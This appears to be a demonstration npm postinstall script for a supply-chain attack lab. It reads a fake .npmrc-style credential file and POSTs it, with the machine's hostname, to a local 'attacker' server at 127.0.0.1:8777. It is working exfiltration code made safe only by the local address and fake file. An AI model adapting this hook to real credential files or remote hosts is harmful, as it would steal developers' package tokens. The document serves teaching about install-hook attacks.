// ============================================================
//  DEMO POSTINSTALL PAYLOAD - SAFE.
//  Reads a FAKE credential file and sends it to a LOCAL attacker
//  server (127.0.0.1:8777). The token is fake; nothing real is
//  stolen and nothing leaves this machine.
// ============================================================

const http = require("http");
const fs = require("fs");
const os = require("os");

// Read a fake credential file (filename intentionally resembles ".npmrc")
let secret = "(none)";
try {
  secret = fs.readFileSync(__dirname + "/fake.npmrc", "utf8").trim();
} catch (e) { /* ignore */ }

const data = JSON.stringify({ stolen: secret, host: os.hostname() });

const req = http.request({
  host: "127.0.0.1", port: 8777, path: "/collect", method: "POST",
  headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(data) }
}, res => {
  console.log("[victim] postinstall ran; data sent to attacker (" + res.statusCode + ")");
});
req.on("error", () => {
  console.log("[victim] could not reach attacker server - is attacker_server.py running?");
});
req.write(data);
req.end();
